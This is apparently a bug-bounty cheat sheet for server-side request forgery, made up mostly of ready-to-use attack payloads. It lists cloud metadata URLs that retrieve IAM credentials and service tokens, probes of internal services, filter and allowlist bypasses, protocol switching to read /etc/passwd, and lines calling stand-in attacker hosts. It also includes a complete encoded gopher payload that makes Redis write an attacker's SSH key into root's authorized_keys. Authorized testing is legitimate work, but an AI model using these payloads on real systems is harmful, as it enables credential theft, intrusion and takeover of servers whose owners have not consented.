# Hunt: Server-Side Request Forgery (SSRF)

## Why SSRF Wins Big

SSRF is the gateway to cloud credential theft, internal service access, and RCE. On cloud-hosted targets, SSRF → metadata → credentials → account takeover is a standard critical chain.

## Finding SSRF Entry Points

### URL Parameters That Fetch Remote Content
```
?url=
?uri=
?endpoint=
?feed=
?host=
?proxy=
?redirect=
?location=
?src=
?source=
?dest=
?destination=
?ref=
?reference=
?fetch=
?load=
?continue=
?domain=
?data=
?img=
?image=
?icon=
?file=
?path=
?open=
?page=
?resource=
?link=
?webhook=
?callback=
```

### Functionality That Often Triggers SSRF
- **File import** — import from URL, Dropbox, Google Drive link
- **PDF generators** — HTML-to-PDF with URL parameter
- **Screenshot services** — website previews, thumbnail generation
- **Webhook configurations** — set your endpoint URL
- **SSO/OAuth** — callback URL parameters
- **XML/SVG upload** — XXE-based SSRF via external entities
- **Image processing** — resize/convert from URL
- **API integrations** — Slack, Zapier, IFTTT-style connectors
- **Email templates** — HTML email with remote images

## Testing Approach

### Step 1: Probe with Canary
Use an out-of-band detector first:
```
https://YOUR-BURP-COLLABORATOR.burpcollaborator.net
https://YOUR-ID.oast.fun
```

If you get a DNS/HTTP callback → SSRF confirmed.

### Step 2: Cloud Metadata
```
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/
http://[fd00:ec2::254]/latest/meta-data/   # IPv6

# GCP
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
# Requires header: Metadata-Flavor: Google

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Requires header: Metadata: true

# Alibaba Cloud
http://100.100.100.200/latest/meta-data/

# Digital Ocean
http://169.254.169.254/metadata/v1/
```

### Step 3: Internal Services
```
http://localhost/
http://127.0.0.1/
http://0.0.0.0/
http://[::1]/
http://127.0.0.1:8080/
http://localhost:8080/admin
http://internal.company.com/
http://10.0.0.1/
http://192.168.1.1/
http://172.16.0.1/

# Common internal ports
http://127.0.0.1:22/     # SSH
http://127.0.0.1:3306/   # MySQL
http://127.0.0.1:5432/   # PostgreSQL
http://127.0.0.1:6379/   # Redis
http://127.0.0.1:27017/  # MongoDB
http://127.0.0.1:9200/   # Elasticsearch
http://127.0.0.1:2375/   # Docker API
http://127.0.0.1:4243/   # Docker API alt
http://127.0.0.1:8500/   # Consul
http://127.0.0.1:8200/   # Vault
```

## Bypass Techniques

### IP Address Obfuscation
```
# Decimal notation
http://2130706433/     = 127.0.0.1
http://3232235521/     = 192.168.0.1

# Octal
http://0177.0.0.1/

# Hex
http://0x7f000001/     = 127.0.0.1
http://0x7f.0.0.1/

# Mixed notation
http://127.1/
http://127.0.1/
http://0x7f.1/

# IPv6
http://[::1]/
http://[0000::1]/
http://[::ffff:7f00:1]/   = ::ffff:127.0.0.1

# URL encoding
http://%31%32%37%2e%30%2e%30%2e%31/

# Double encoding
http://127%252E0%252E0%252E1/
```

### DNS Rebinding
Register a domain that resolves to your server first (passes allowlist check), then rebinds to 127.0.0.1 on second resolution.
Tools: `singularity.me`, custom DNS server

### Redirect-Based Bypass
If the app follows redirects:
```
http://your-server.com/redirect → 302 → http://169.254.169.254/
```

### Protocol Switching
```
file:///etc/passwd
dict://127.0.0.1:6379/info     # Redis
gopher://127.0.0.1:6379/_INFO  # Gopher protocol for Redis RCE
gopher://127.0.0.1:9200/_      # Elasticsearch
gopher://127.0.0.1:3306/_%00   # MySQL (pre-auth)
sftp://attacker.com:11111/
ldap://attacker.com/
```

### Open Redirect Chaining
```
?url=https://target.com/redirect?to=http://169.254.169.254/
```

### Allowlist Bypass
```
# When only target.com is allowed:
http://target.com@169.254.169.254/      # @ trick
http://169.254.169.254#.target.com/    # Fragment
http://169.254.169.254?.target.com/    # Query
http://target.com.attacker.com/        # Subdomain trick
```

## Blind SSRF

When there's no response body, use out-of-band:
```bash
# Your collaborator URL
https://abc123.burpcollaborator.net

# Or interactsh
interactsh-client -v
# Use generated URL as SSRF payload
```

Look for DNS callbacks even when HTTP fails — many WAFs block HTTP but DNS leaks through.

## SSRF to RCE via Redis Gopher

```
# Gopher payload to write SSH key via Redis
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2456%0D%0A%0A%0Assh-rsa AAAA...YOUR_KEY... attacker%40evil%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A%2Froot%2F.ssh%2F%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%2412%0D%0Aauthorized_keys%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| AWS metadata → IAM credentials | Critical |
| Internal admin panel access | Critical |
| Redis/Memcache → RCE via Gopher | Critical |
| Internal IP range enumeration | High |
| Blind SSRF (confirmed callback only) | Medium |
| SSRF to public internet only | Low |
